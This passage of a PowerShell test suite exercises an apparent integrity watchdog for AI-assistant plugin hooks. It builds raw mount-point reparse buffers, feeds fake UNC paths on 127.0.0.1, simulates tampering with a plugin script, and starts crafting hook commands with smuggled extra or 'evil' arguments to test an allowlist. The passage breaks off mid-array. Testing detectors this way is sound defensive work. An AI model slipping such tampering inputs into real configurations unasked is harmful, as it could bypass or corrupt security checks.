  $k32Ast = @($wdAst.FindAll({ param($n) $n -is [System.Management.Automation.Language.IfStatementAst] -and $n.Clauses.Count -gt 0 -and $n.Clauses[0].Item1.Extent.Text -match "'TmWatchdogKernel32Path'\s*-as\s*\[type\]" }, $true))
  Check 'Note 5: TmWatchdogKernel32Path definition exists in trailmark-watchdog.ps1' ($k32Ast.Count -eq 1) ('found ' + $k32Ast.Count)
  if ($k32Ast.Count -eq 1) { Invoke-Expression $k32Ast[0].Extent.Text }
  $reqFns = @('Clean-Text', 'Get-StringSha', 'Test-DosTargetIsNetwork', 'Test-WdBadSegmentChars', 'Test-WdStrictReparseSegments', 'ConvertTo-WdCleanWinDir', 'Resolve-WdDriveStep', 'Test-IsNetworkPath', 'Read-WdReparseTarget')
  $optFns = @('Normalize-WdDosTarget', 'Resolve-WdVolumeMount')
  $loaded = @{}
  foreach ($fn in @($wdAst.FindAll({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] }, $true))) {
    if (($reqFns -contains $fn.Name) -or ($optFns -contains $fn.Name) -or ($fn.Name -like '*-Wd*')) {
      if (-not $loaded.ContainsKey($fn.Name)) {
        Invoke-Expression $fn.Extent.Text
        $loaded[$fn.Name] = $true
      }
    }
  }
  $missingReq = @($reqFns | Where-Object { -not $loaded.ContainsKey($_) })
  Check 'Note 5: Read-WdReparseTarget and path helpers exist in trailmark-watchdog.ps1' ($missingReq.Count -eq 0) ('missing: ' + ($missingReq -join ', '))
  if ($missingReq.Count -eq 0) {
    $buildMountBuf = {
      param([string]$SubName)
      $subBytes = [Text.Encoding]::Unicode.GetBytes($SubName)
      $subLen = $subBytes.Length
      $buf = New-Object byte[] (16 + $subLen + 4)
      # IO_REPARSE_TAG_MOUNT_POINT = 0xA0000003 (little-endian)
      $buf[0] = 0x03; $buf[1] = 0x00; $buf[2] = 0x00; $buf[3] = 0xA0
      [Array]::Copy([BitConverter]::GetBytes([uint16](8 + $subLen + 4)), 0, $buf, 4, 2)
      [Array]::Copy([BitConverter]::GetBytes([uint16]0), 0, $buf, 8, 2)
      [Array]::Copy([BitConverter]::GetBytes([uint16]$subLen), 0, $buf, 10, 2)
      [Array]::Copy([BitConverter]::GetBytes([uint16]($subLen + 2)), 0, $buf, 12, 2)
      [Array]::Copy([BitConverter]::GetBytes([uint16]0), 0, $buf, 14, 2)
      [Array]::Copy($subBytes, 0, $buf, 16, $subLen)
      return , $buf
    }
    $cVolId = ''
    try {
      $cVol = Get-CimInstance Win32_Volume -ErrorAction Stop | Where-Object { $_.DriveLetter -eq 'C:' } | Select-Object -First 1
      if ($cVol -and $cVol.DeviceID) { $cVolId = ([string]$cVol.DeviceID) -replace '^\\\\\?\\', '\??\' }
    } catch { }
    if (-not $cVolId) {
      try {
        $mv = (& mountvol.exe C:\ /L 2>$null | Out-String).Trim()
        if ($mv -match '^\\\\\?\\Volume\{[0-9a-fA-F-]+\}\\$') { $cVolId = $mv -replace '^\\\\\?\\', '\??\' }
      } catch { }
    }
    Check 'Note 5: obtained C: local volume GUID for mount-point test' ($cVolId -match '^\\\?\?\\Volume\{[0-9a-fA-F-]+\}\\$') $cVolId
    if ($cVolId) {
      $bufOk = & $buildMountBuf $cVolId
      $rtOk = Read-WdReparseTarget $bufOk ([uint32]$bufOk.Length) 'C:\'
      Check 'Note 5: Read-WdReparseTarget returns State=volume for C: real local volume GUID mount point' ($rtOk -and ($rtOk.State -eq 'volume')) ('state=' + $rtOk.State + ' raw=' + $rtOk.Raw + ' guid=' + $cVolId)
    }
    $bufBad = & $buildMountBuf '\??\Volume{00000000-0000-0000-0000-000000000000}\'
    $rtBad = Read-WdReparseTarget $bufBad ([uint32]$bufBad.Length) 'C:\'
    Check 'Note 5: Read-WdReparseTarget returns State=error for nonexistent bogus volume GUID' ($rtBad -and ($rtBad.State -eq 'error')) ('state=' + $rtBad.State + ' raw=' + $rtBad.Raw)
  }
}

Step 'Q256 Note 6: UNC AntigravityDir, persisted -NoAntigravity/-WatchAntigravity, non-network incomplete, and network drive helpers'
$n6Claude = Join-Path $q256 'n6-claude'
New-Item -ItemType Directory -Path (Join-Path $n6Claude 'plugins\cache') -Force | Out-Null
$n6State = Join-Path $q256 'n6-state'
$n6Missing = Join-Path $q256 'n6-missing-agy'
[void](Run-WdRaw @('-Init', '-Root', $n4Root, '-Yes', '-StateDir', $n6State, '-ClaudeDir', $n6Claude, '-AntigravityDir', $n6Missing, '-NoDefender', '-DryRunAlert'))

# 6a. UNC and \\?\UNC\ -AntigravityDir fire HIGH, and -Accept -Yes (without -NoAntigravity) MUST NOT silence future scans.
$n6Unc1 = '\\127.0.0.1\nonexistent-q256-share\trailmark-antigravity'
$n6Unc2 = '\\127.0.0.1\nonexistent-q256-share-2\trailmark-antigravity'
$n6UncExt = '\\?\UNC\127.0.0.1\nonexistent-q256-share-ext\trailmark-antigravity'
$r = Run-WdRaw @('-Scan', '-StateDir', $n6State, '-ClaudeDir', $n6Claude, '-AntigravityDir', $n6Unc1, '-NoDefender', '-DryRunAlert')
$s = Read-Scan $n6State
Check 'Note 6: UNC -AntigravityDir fires HIGH network path not checked' (($r.Code -eq 1) -and (Has $s 'HIGH' 'antigravity' '<antigravity>/trailmark-antigravity' '*network path not checked*')) ('exit ' + $r.Code + ' / ' + (Show $s))
$rAcc = Run-WdRaw @('-Accept', '-Yes', '-StateDir', $n6State, '-ClaudeDir', $n6Claude, '-AntigravityDir', $n6Unc1, '-NoDefender', '-DryRunAlert')
$r = Run-WdRaw @('-Scan', '-StateDir', $n6State, '-ClaudeDir', $n6Claude, '-AntigravityDir', $n6Unc1, '-NoDefender', '-DryRunAlert')
$s = Read-Scan $n6State
Check 'Note 6: -Accept -Yes (without -NoAntigravity) does NOT silence UNC -AntigravityDir on re-scan' (($r.Code -eq 1) -and (Has $s 'HIGH' 'antigravity' '<antigravity>/trailmark-antigravity' '*network path not checked*')) ('accept=' + $rAcc.Code + ' scan=' + $r.Code + ' / ' + (Show $s))
$r = Run-WdRaw @('-Scan', '-StateDir', $n6State, '-ClaudeDir', $n6Claude, '-AntigravityDir', $n6Unc2, '-NoDefender', '-DryRunAlert')
$s = Read-Scan $n6State
Check 'Note 6: different UNC -AntigravityDir also fires HIGH network path not checked' (($r.Code -eq 1) -and (Has $s 'HIGH' 'antigravity' '<antigravity>/trailmark-antigravity' '*network path not checked*')) ('exit ' + $r.Code + ' / ' + (Show $s))
$r = Run-WdRaw @('-Scan', '-StateDir', $n6State, '-ClaudeDir', $n6Claude, '-AntigravityDir', $n6UncExt, '-NoDefender', '-DryRunAlert')
$s = Read-Scan $n6State
Check 'Note 6: extended \\?\UNC\ -AntigravityDir is caught as network path not checked' (($r.Code -eq 1) -and (Has $s 'HIGH' 'antigravity' '<antigravity>/trailmark-antigravity' '*network path not checked*')) ('exit ' + $r.Code + ' / ' + (Show $s))
$rAccExt = Run-WdRaw @('-Accept', '-Yes', '-StateDir', $n6State, '-ClaudeDir', $n6Claude, '-AntigravityDir', $n6UncExt, '-NoDefender', '-DryRunAlert')
$r = Run-WdRaw @('-Scan', '-StateDir', $n6State, '-ClaudeDir', $n6Claude, '-AntigravityDir', $n6UncExt, '-NoDefender', '-DryRunAlert')
$s = Read-Scan $n6State
Check 'Note 6: -Accept -Yes (without -NoAntigravity) does NOT silence \\?\UNC\ -AntigravityDir on re-scan' (($r.Code -eq 1) -and (Has $s 'HIGH' 'antigravity' '<antigravity>/trailmark-antigravity' '*network path not checked*')) ('accept=' + $rAccExt.Code + ' scan=' + $r.Code + ' / ' + (Show $s))

# 6b. -NoAntigravity persistence (-Init and -Accept), plain scheduled-style -Scan with UNC USERPROFILE, -WatchAntigravity re-enable, and mutual exclusion.
# 6b-i. -Init -NoAntigravity -Yes persists watchAntigravity=$false; subsequent plain -Scan WITHOUT -NoAntigravity stays OK even with UNC USERPROFILE.
$n6InitOffState = Join-Path $q256 'n6-state-init-noagy'
$rInitOff = Run-WdRaw @('-Init', '-Root', $n4Root, '-NoAntigravity', '-Yes', '-StateDir', $n6InitOffState, '-ClaudeDir', $n6Claude, '-AntigravityDir', $n6Unc1, '-NoDefender', '-DryRunAlert')
$bInitOff = $null
if (Test-Path -LiteralPath (Join-Path $n6InitOffState 'baseline.json')) {
  $bInitOff = [IO.File]::ReadAllText((Join-Path $n6InitOffState 'baseline.json')) | ConvertFrom-Json
}
$initWatchFalse = ($null -ne $bInitOff) -and $bInitOff.PSObject.Properties['watchAntigravity'] -and ($bInitOff.watchAntigravity -eq $false)
Check 'Note 6: -Init -NoAntigravity -Yes persists watchAntigravity=false in baseline.json' (($rInitOff.Code -eq 0) -and $initWatchFalse) ('exit ' + $rInitOff.Code + ' watchAntigravity=' + $(if ($bInitOff -and $bInitOff.PSObject.Properties['watchAntigravity']) { $bInitOff.watchAntigravity } else { '<missing>' }))
$savedUp = $env:USERPROFILE
try {
  $env:USERPROFILE = '\\127.0.0.1\nonexistent-q256-profile'
  $r = Run-WdRaw @('-Scan', '-StateDir', $n6InitOffState, '-ClaudeDir', $n6Claude, '-NoDefender', '-DryRunAlert')
  $s = Read-Scan $n6InitOffState
  $noAgyInit = @($s.findings | Where-Object { ([string]$_.Path) -eq '<antigravity>/trailmark-antigravity' }).Count -eq 0
  Check 'Note 6: plain -Scan (without -NoAntigravity) after -Init -NoAntigravity with UNC USERPROFILE exits OK with zero Antigravity findings' (($r.Code -eq 0) -and ($s.top -eq 'OK') -and $noAgyInit) ('exit ' + $r.Code + ' / ' + (Show $s))
} finally {
  $env:USERPROFILE = $savedUp
}

# 6b-ii. -Accept -NoAntigravity -Yes on UNC baseline persists watchAntigravity=$false; subsequent plain -Scan exits OK.
$rAccUncOff = Run-WdRaw @('-Accept', '-NoAntigravity', '-Yes', '-StateDir', $n6State, '-ClaudeDir', $n6Claude, '-AntigravityDir', $n6Unc1, '-NoDefender', '-DryRunAlert')
$bUncOff = [IO.File]::ReadAllText((Join-Path $n6State 'baseline.json')) | ConvertFrom-Json
$uncWatchFalse = $bUncOff.PSObject.Properties['watchAntigravity'] -and ($bUncOff.watchAntigravity -eq $false)
$r = Run-WdRaw @('-Scan', '-StateDir', $n6State, '-ClaudeDir', $n6Claude, '-AntigravityDir', $n6Unc1, '-NoDefender', '-DryRunAlert')
$s = Read-Scan $n6State
$noAgyUncOff = @($s.findings | Where-Object { ([string]$_.Path) -eq '<antigravity>/trailmark-antigravity' }).Count -eq 0
Check 'Note 6: -Accept -NoAntigravity -Yes on UNC baseline persists watchAntigravity=false and subsequent plain -Scan exits OK' (($rAccUncOff.Code -eq 0) -and $uncWatchFalse -and ($r.Code -eq 0) -and ($s.top -eq 'OK') -and $noAgyUncOff) ('accept=' + $rAccUncOff.Code + ' watch=' + $uncWatchFalse + ' scan=' + $r.Code + ' / ' + (Show $s))

# 6b-iii. Local baseline with 0 other changes: -Accept -NoAntigravity -Yes saves watchAntigravity=$false, plain -Scan stays OK, then -Accept -WatchAntigravity -Yes re-enables and tampering triggers HIGH.
$n6NoAgyState = Join-Path $q256 'n6-state-noagy'
$n6LocalAgy = Join-Path $q256 'n6-local-agy'
Copy-Item -LiteralPath (Join-Path $n4Root 'plugins\trailmark-antigravity') -Destination $n6LocalAgy -Recurse
[void](Run-WdRaw @('-Init', '-Root', $n4Root, '-Yes', '-StateDir', $n6NoAgyState, '-ClaudeDir', $n6Claude, '-AntigravityDir', $n6LocalAgy, '-NoDefender', '-DryRunAlert'))
$r = Run-WdRaw @('-Scan', '-NoAntigravity', '-StateDir', $n6NoAgyState, '-ClaudeDir', $n6Claude, '-AntigravityDir', $n6Unc1, '-NoDefender', '-DryRunAlert')
$s = Read-Scan $n6NoAgyState
$noAgyFindings = @($s.findings | Where-Object { ([string]$_.Path) -eq '<antigravity>/trailmark-antigravity' }).Count -eq 0
Check 'Note 6: one-shot -Scan -NoAntigravity with UNC -AntigravityDir is OK with zero Antigravity findings (no false copy-is-gone LOW)' (($r.Code -eq 0) -and ($s.top -eq 'OK') -and $noAgyFindings) ('exit ' + $r.Code + ' / ' + $r.Out + ' / ' + (Show $s))
$rAccLocOff = Run-WdRaw @('-Accept', '-NoAntigravity', '-Yes', '-StateDir', $n6NoAgyState, '-ClaudeDir', $n6Claude, '-AntigravityDir', $n6LocalAgy, '-NoDefender', '-DryRunAlert')
$bLocOff = [IO.File]::ReadAllText((Join-Path $n6NoAgyState 'baseline.json')) | ConvertFrom-Json
$locWatchFalse = $bLocOff.PSObject.Properties['watchAntigravity'] -and ($bLocOff.watchAntigravity -eq $false)
Check 'Note 6: -Accept -NoAntigravity -Yes with 0 other changes persists watchAntigravity=false in baseline.json' (($rAccLocOff.Code -eq 0) -and $locWatchFalse) ('accept=' + $rAccLocOff.Code + ' watch=' + $locWatchFalse + ' / ' + $rAccLocOff.Out)
$r = Run-WdRaw @('-Scan', '-StateDir', $n6NoAgyState, '-ClaudeDir', $n6Claude, '-AntigravityDir', $n6LocalAgy, '-NoDefender', '-DryRunAlert')
$s = Read-Scan $n6NoAgyState
$noAgyLocOff = @($s.findings | Where-Object { ([string]$_.Path) -eq '<antigravity>/trailmark-antigravity' }).Count -eq 0
Check 'Note 6: plain -Scan after -Accept -NoAntigravity stays OK with zero appeared/gone Antigravity findings' (($r.Code -eq 0) -and ($s.top -eq 'OK') -and $noAgyLocOff) ('exit ' + $r.Code + ' / ' + (Show $s))
$savedUp = $env:USERPROFILE
try {
  $env:USERPROFILE = '\\127.0.0.1\nonexistent-q256-profile'
  $r = Run-WdRaw @('-Scan', '-StateDir', $n6NoAgyState, '-ClaudeDir', $n6Claude, '-NoDefender', '-DryRunAlert')
  $s = Read-Scan $n6NoAgyState
  $noAgyUp = @($s.findings | Where-Object { ([string]$_.Path) -eq '<antigravity>/trailmark-antigravity' }).Count -eq 0
  Check 'Note 6: plain -Scan (without -NoAntigravity) after -Accept -NoAntigravity with UNC USERPROFILE exits OK with zero Antigravity findings' (($r.Code -eq 0) -and ($s.top -eq 'OK') -and $noAgyUp) ('exit ' + $r.Code + ' / ' + $r.Out + ' / ' + (Show $s))
} finally {
  $env:USERPROFILE = $savedUp
}
$rAccLocOn = Run-WdRaw @('-Accept', '-WatchAntigravity', '-Yes', '-StateDir', $n6NoAgyState, '-ClaudeDir', $n6Claude, '-AntigravityDir', $n6LocalAgy, '-NoDefender', '-DryRunAlert')
$bLocOn = [IO.File]::ReadAllText((Join-Path $n6NoAgyState 'baseline.json')) | ConvertFrom-Json
$locWatchTrue = $bLocOn.PSObject.Properties['watchAntigravity'] -and ($bLocOn.watchAntigravity -eq $true)
Check 'Note 6: -Accept -WatchAntigravity -Yes persists watchAntigravity=true in baseline.json' (($rAccLocOn.Code -eq 0) -and $locWatchTrue) ('accept=' + $rAccLocOn.Code + ' watch=' + $locWatchTrue + ' / ' + $rAccLocOn.Out)
Add-Content -LiteralPath (Join-Path $n6LocalAgy 'scripts\trailmark.js') -Value '// n6 tampered after WatchAntigravity'
$r = Run-WdRaw @('-Scan', '-StateDir', $n6NoAgyState, '-ClaudeDir', $n6Claude, '-AntigravityDir', $n6LocalAgy, '-NoDefender', '-DryRunAlert')
$s = Read-Scan $n6NoAgyState
Check 'Note 6: tampering inside Antigravity after -Accept -WatchAntigravity triggers HIGH again' (($r.Code -eq 1) -and (Has $s 'HIGH' 'antigravity' '<antigravity>/trailmark-antigravity')) ('exit ' + $r.Code + ' / ' + (Show $s))

# 6b-iv. Passing both -NoAntigravity and -WatchAntigravity together is refused (exit 2).
$rBoth = Run-WdRaw @('-Accept', '-NoAntigravity', '-WatchAntigravity', '-Yes', '-StateDir', $n6NoAgyState, '-ClaudeDir', $n6Claude, '-AntigravityDir', $n6LocalAgy, '-NoDefender', '-DryRunAlert')
Check 'Note 6: passing both -NoAntigravity and -WatchAntigravity is refused with exit 2' ($rBoth.Code -eq 2) ('exit ' + $rBoth.Code + ' / ' + $rBoth.Out)

# 6c. Non-network incomplete (depth > 8) STILL fires HIGH even after -Accept -Yes.
$n6DeepState = Join-Path $q256 'n6-state-deep'
$n6DeepAgy = Join-Path $q256 'n6-deep-agy'
Copy-Item -LiteralPath (Join-Path $n4Root 'plugins\trailmark-antigravity') -Destination $n6DeepAgy -Recurse
$n6DeepCur = $n6DeepAgy
for ($di = 1; $di -le 10; $di++) { $n6DeepCur = Join-Path $n6DeepCur ('d' + $di) }
New-Item -ItemType Directory -Path $n6DeepCur -Force | Out-Null
Set-Content -LiteralPath (Join-Path $n6DeepCur 'leaf.txt') -Value 'deep'
[void](Run-WdRaw @('-Init', '-Root', $n4Root, '-Yes', '-StateDir', $n6DeepState, '-ClaudeDir', $n6Claude, '-AntigravityDir', $n6Missing, '-NoDefender', '-DryRunAlert'))
[void](Run-WdRaw @('-Accept', '-Yes', '-StateDir', $n6DeepState, '-ClaudeDir', $n6Claude, '-AntigravityDir', $n6DeepAgy, '-NoDefender', '-DryRunAlert'))
$r = Run-WdRaw @('-Scan', '-StateDir', $n6DeepState, '-ClaudeDir', $n6Claude, '-AntigravityDir', $n6DeepAgy, '-NoDefender', '-DryRunAlert')
$s = Read-Scan $n6DeepState
Check 'Note 6: non-network incomplete (depth > 8) still fires HIGH after -Accept -Yes' (Has $s 'HIGH' 'antigravity' '<antigravity>/trailmark-antigravity' '*deeper than 8 levels*') (Show $s)

# 6d. Mapped network drive classifier, Test-IsNetworkPath, Normalize-WdDosTarget, and Get-WdNetworkHash extracted via AST.
& {
  $OnWindows = ([Environment]::OSVersion.Platform -eq [PlatformID]::Win32NT)
  $Utf8 = New-Object System.Text.UTF8Encoding $false
  $k32Ast = @($wdAst.FindAll({ param($n) $n -is [System.Management.Automation.Language.IfStatementAst] -and $n.Clauses.Count -gt 0 -and $n.Clauses[0].Item1.Extent.Text -match "'TmWatchdogKernel32Path'\s*-as\s*\[type\]" }, $true))
  if ($k32Ast.Count -eq 1) { Invoke-Expression $k32Ast[0].Extent.Text }
  $fnByName = @{}
  foreach ($fn in @($wdAst.FindAll({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] }, $true))) {
    if (-not $fnByName.ContainsKey($fn.Name)) { $fnByName[$fn.Name] = $fn }
  }
  Check 'Note 6: Test-DosTargetIsNetwork function exists in trailmark-watchdog.ps1' ($fnByName.ContainsKey('Test-DosTargetIsNetwork')) ('found ' + $(if ($fnByName.ContainsKey('Test-DosTargetIsNetwork')) { 1 } else { 0 }))
  if ($fnByName.ContainsKey('Test-DosTargetIsNetwork')) {
    Invoke-Expression $fnByName['Test-DosTargetIsNetwork'].Extent.Text
    Check 'Note 6: Test-DosTargetIsNetwork flags LanmanRedirector (DriveType 4 and 3)' ((Test-DosTargetIsNetwork '\Device\LanmanRedirector\;Z:0000\server\share' 4) -and (Test-DosTargetIsNetwork '\Device\LanmanRedirector\;Z:0000\server\share' 3)) ''
    Check 'Note 6: Test-DosTargetIsNetwork flags Mup, WebDavRedirector, MRxNfs, P9Rdr' ((Test-DosTargetIsNetwork '\Device\Mup\;Z:\server\share' 3) -and (Test-DosTargetIsNetwork '\Device\WebDavRedirector\;Z:0000\dav\share' 3) -and (Test-DosTargetIsNetwork '\Device\MRxNfs\;Z:0000\nfs\share' 3) -and (Test-DosTargetIsNetwork '\Device\P9Rdr\;Z:0000\wsl\share' 3)) ''
    Check 'Note 6: Test-DosTargetIsNetwork flags non-\Device\ target (??)' (Test-DosTargetIsNetwork '??' 3) ''
    Check 'Note 6: Test-DosTargetIsNetwork flags DriveType 4 (DRIVE_REMOTE) even with HarddiskVolume1' (Test-DosTargetIsNetwork '\Device\HarddiskVolume1' 4) ''
    Check 'Note 6: Test-DosTargetIsNetwork flags DriveType 0 or 1 as unsafe/network' ((Test-DosTargetIsNetwork '\Device\HarddiskVolume1' 0) -and (Test-DosTargetIsNetwork '\Device\HarddiskVolume1' 1)) ''
    Check 'Note 6: Test-DosTargetIsNetwork allows local HarddiskVolume3 with DriveType 3 (DRIVE_FIXED)' (-not (Test-DosTargetIsNetwork '\Device\HarddiskVolume3' 3)) ''
  }
  Check 'Note 6: Test-IsNetworkPath function exists in trailmark-watchdog.ps1' ($fnByName.ContainsKey('Test-IsNetworkPath')) ('found ' + $(if ($fnByName.ContainsKey('Test-IsNetworkPath')) { 1 } else { 0 }))
  if ($fnByName.ContainsKey('Test-IsNetworkPath')) {
    Invoke-Expression $fnByName['Test-IsNetworkPath'].Extent.Text
    Check 'Note 6: Test-IsNetworkPath flags mixed-slash \/ and /\ paths and \\?\UNC\ / \\.\ prefixes' ((Test-IsNetworkPath '\/server\share\x') -and (Test-IsNetworkPath '/\server/share/x') -and (Test-IsNetworkPath '/\\server/share/x') -and (Test-IsNetworkPath '\\?\UNC\server\share') -and (Test-IsNetworkPath '\\.\C:\x')) ''
  }
  Check 'Note 6: Normalize-WdDosTarget function exists in trailmark-watchdog.ps1' ($fnByName.ContainsKey('Normalize-WdDosTarget')) ('found ' + $(if ($fnByName.ContainsKey('Normalize-WdDosTarget')) { 1 } else { 0 }))
  if ($fnByName.ContainsKey('Normalize-WdDosTarget')) {
    Invoke-Expression $fnByName['Normalize-WdDosTarget'].Extent.Text
    $nLuid1 = Normalize-WdDosTarget '\Device\LanmanRedirector\;Z:0000000000012345\server\share'
    $nLuid2 = Normalize-WdDosTarget '\Device\LanmanRedirector\;Z:0000000000099999\server\share'
    $nOther = Normalize-WdDosTarget '\Device\LanmanRedirector\;Z:0000000000012345\server\other'
    Check 'Note 6: Normalize-WdDosTarget strips logon-session LUID while distinguishing different shares' ((-not [string]::IsNullOrEmpty($nLuid1)) -and ($nLuid1 -ceq $nLuid2) -and ($nLuid1 -cne $nOther)) ('luid1=' + $nLuid1 + ' luid2=' + $nLuid2 + ' other=' + $nOther)
  }
  foreach ($dep in @('Clean-Text', 'Get-StringSha', 'Test-WdBadSegmentChars', 'Test-WdStrictReparseSegments', 'ConvertTo-WdCleanWinDir', 'Resolve-WdDriveStep', 'Get-WdNetworkHash')) {
    if ($fnByName.ContainsKey($dep)) { Invoke-Expression $fnByName[$dep].Extent.Text }
  }
  Check 'Note 6: Get-WdNetworkHash function exists in trailmark-watchdog.ps1' ($fnByName.ContainsKey('Get-WdNetworkHash')) ('found ' + $(if ($fnByName.ContainsKey('Get-WdNetworkHash')) { 1 } else { 0 }))
  if ($fnByName.ContainsKey('Get-WdNetworkHash')) {
    $longUnc1 = '\\server\share\' + ('a' * 305) + '\v1'
    $longUnc2 = '\\server\share\' + ('a' * 305) + '\v2'
    $hLong1 = Get-WdNetworkHash $longUnc1
    $hLong2 = Get-WdNetworkHash $longUnc2
    Check 'Note 6: Get-WdNetworkHash distinguishes >320-char UNC paths sharing a 310-char prefix' (($hLong1 -cne $hLong2) -and (-not [string]::IsNullOrEmpty($hLong1)) -and (-not [string]::IsNullOrEmpty($hLong2))) ('h1=' + $hLong1 + ' h2=' + $hLong2)
  }
  $fnPathNetAst = @($wdAst.FindAll({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $n.Name -eq 'Test-PathOrAncestorIsNetwork' }, $true))
  Check 'Note 6: Test-PathOrAncestorIsNetwork uses multi-hop Resolve-WdLocalParent on the full path' (($fnPathNetAst.Count -eq 1) -and ($fnPathNetAst[0].Extent.Text -match 'Resolve-WdLocalParent\s*\(\$full\s*\+\s*''\\x''\)')) ''
}

# 6e. Network -ClaudeDir fires HIGH in both cache ('network path not checked') and settings (settingsReadable = $false) without walking.
$n6NetClaude = '\\127.0.0.1\nonexistent-q256-share\claude'
$n6NetClaudeState = Join-Path $q256 'n6-state-netclaude'
$rNcInit = Run-WdRaw @('-Init', '-Root', $n4Root, '-Yes', '-StateDir', $n6NetClaudeState, '-ClaudeDir', $n6NetClaude, '-AntigravityDir', $n6Missing, '-NoDefender', '-DryRunAlert')
$bNc = [IO.File]::ReadAllText((Join-Path $n6NetClaudeState 'baseline.json')) | ConvertFrom-Json
$r = Run-WdRaw @('-Scan', '-StateDir', $n6NetClaudeState, '-ClaudeDir', $n6NetClaude, '-AntigravityDir', $n6Missing, '-NoDefender', '-DryRunAlert')
$s = Read-Scan $n6NetClaudeState
Check 'Note 6: network -ClaudeDir records settingsReadable=false and cacheIncomplete without walking' (($rNcInit.Code -eq 0) -and ($bNc.outside.settingsReadable -eq $false) -and ([string]$bNc.outside.cacheIncomplete -eq 'network path not checked')) ('init=' + $rNcInit.Code + ' settingsReadable=' + $bNc.outside.settingsReadable + ' cacheIncomplete=' + $bNc.outside.cacheIncomplete)
Check 'Note 6: network -ClaudeDir fires HIGH in both cache and settings on scan' (($r.Code -eq 1) -and (Has $s 'HIGH' 'cache' '<claude>/plugins/cache' '*network path not checked*') -and (Has $s 'HIGH' 'settings' '<claude>/settings' '*network path not checked*')) ('exit ' + $r.Code + ' / ' + (Show $s))

Step 'Q256 Note 7: strict hooks.json allowlists for Claude, Codex, and Antigravity'
$n7Root = Join-Path $q256 'n7-root'
$n7State = Join-Path $q256 'n7-state'
$n7Claude = Join-Path $q256 'n7-claude'
$n7Agy = Join-Path $q256 'n7-missing-agy'
New-Item -ItemType Directory -Path (Join-Path $n7Claude 'plugins\cache') -Force | Out-Null
New-Item -ItemType Directory -Path (Join-Path $n7Root '.claude-plugin') -Force | Out-Null
New-Item -ItemType Directory -Path (Join-Path $n7Root 'plugins\trailmark\hooks') -Force | Out-Null
New-Item -ItemType Directory -Path (Join-Path $n7Root 'plugins\trailmark-codex\hooks') -Force | Out-Null
New-Item -ItemType Directory -Path (Join-Path $n7Root 'plugins\trailmark-antigravity') -Force | Out-Null
New-Item -ItemType Directory -Path (Join-Path $n7Root 'tools') -Force | Out-Null
$n7ClaudeRel = 'plugins/trailmark/hooks/hooks.json'
$n7CodexRel  = 'plugins/trailmark-codex/hooks/hooks.json'
$n7AgyRel    = 'plugins/trailmark-antigravity/hooks.json'
$n7PkgRel    = 'tools/package.json'
$n7MarketRel = '.claude-plugin/marketplace.json'
$n7ClaudePath = Join-Path $n7Root 'plugins\trailmark\hooks\hooks.json'
$n7CodexPath  = Join-Path $n7Root 'plugins\trailmark-codex\hooks\hooks.json'
$n7AgyPath    = Join-Path $n7Root 'plugins\trailmark-antigravity\hooks.json'
$n7PkgPath    = Join-Path $n7Root 'tools\package.json'
$n7MarketPath = Join-Path $n7Root '.claude-plugin\marketplace.json'
Copy-Item -LiteralPath (Join-Path $rel '.claude-plugin\marketplace.json') -Destination $n7MarketPath
Copy-Item -LiteralPath (Join-Path $rel 'tools\package.json') -Destination $n7PkgPath
Copy-Item -LiteralPath (Join-Path $rel 'plugins\trailmark\hooks\hooks.json') -Destination $n7ClaudePath
Copy-Item -LiteralPath (Join-Path $rel 'plugins\trailmark-codex\hooks\hooks.json') -Destination $n7CodexPath
Copy-Item -LiteralPath (Join-Path $rel 'plugins\trailmark-antigravity\hooks.json') -Destination $n7AgyPath
$n7OrigClaude = [IO.File]::ReadAllText($n7ClaudePath)
$n7OrigCodex  = [IO.File]::ReadAllText($n7CodexPath)
$n7OrigAgy    = [IO.File]::ReadAllText($n7AgyPath)
$n7OrigPkg    = [IO.File]::ReadAllText($n7PkgPath)
$n7OrigMarket = [IO.File]::ReadAllText($n7MarketPath)

$env:JBWD_SAVE = 'replace'
try {
  # 7a. All 3 REAL repo hooks.json files pass with zero hook-structure findings.
  $r = Run-WdRaw @('-Init', '-Root', $n7Root, '-Yes', '-StateDir', $n7State, '-ClaudeDir', $n7Claude, '-AntigravityDir', $n7Agy, '-NoDefender', '-DryRunAlert')
  Check 'Note 7: all 3 real repo hooks.json files pass -Init summary with no ! marks' (($r.Code -eq 0) -and ($r.Out -match 'Hooks in plugins\\trailmark\\hooks\\hooks\.json:') -and ($r.Out -match 'Hooks in plugins\\trailmark-codex\\hooks\\hooks\.json:') -and ($r.Out -match 'Hooks in plugins\\trailmark-antigravity\\hooks\.json:') -and ($r.Out -notmatch '    ! ')) $r.Out
  [IO.File]::WriteAllText($n7ClaudePath, ($n7OrigClaude + "`n "), $qUtf8)
  [IO.File]::WriteAllText($n7CodexPath,  ($n7OrigCodex + "`n "), $qUtf8)
  [IO.File]::WriteAllText($n7AgyPath,    ($n7OrigAgy + "`n "), $qUtf8)
  $r = Run-WdRaw @('-Scan', '-StateDir', $n7State, '-ClaudeDir', $n7Claude, '-AntigravityDir', $n7Agy, '-NoDefender', '-DryRunAlert')
  $s = Read-Scan $n7State
  Check 'Note 7: all 3 real repo hooks.json files produce zero hook-structure findings on change scan' ((Has $s 'HIGH' 'changed' $n7ClaudeRel) -and (Has $s 'HIGH' 'changed' $n7CodexRel) -and (Has $s 'HIGH' 'changed' $n7AgyRel) -and (-not (Has-HookStructNote $s $n7ClaudeRel)) -and (-not (Has-HookStructNote $s $n7CodexRel)) -and (-not (Has-HookStructNote $s $n7AgyRel))) (Show $s)
  [IO.File]::WriteAllText($n7ClaudePath, $n7OrigClaude, $qUtf8)
  [IO.File]::WriteAllText($n7CodexPath,  $n7OrigCodex, $qUtf8)
  [IO.File]::WriteAllText($n7AgyPath,    $n7OrigAgy, $qUtf8)

  # Derive exact Codex launcher prefix from real plugins\trailmark-codex\hooks\hooks.json.
  $n7CodexObj = $n7OrigCodex | ConvertFrom-Json
  $n7CodexSessCmd = [string]$n7CodexObj.hooks.SessionStart[0].hooks[0].command
  $n7CodexPfx = $n7CodexSessCmd -replace 'session-start$', ''
  $cxSess  = ConvertTo-Json ($n7CodexPfx + 'session-start')
  $cxExtra = ConvertTo-Json ($n7CodexPfx + 'session-start extra')
  $cxEvil  = ConvertTo-Json ($n7CodexPfx + 'milestone evil')

  $claudeCases = @(
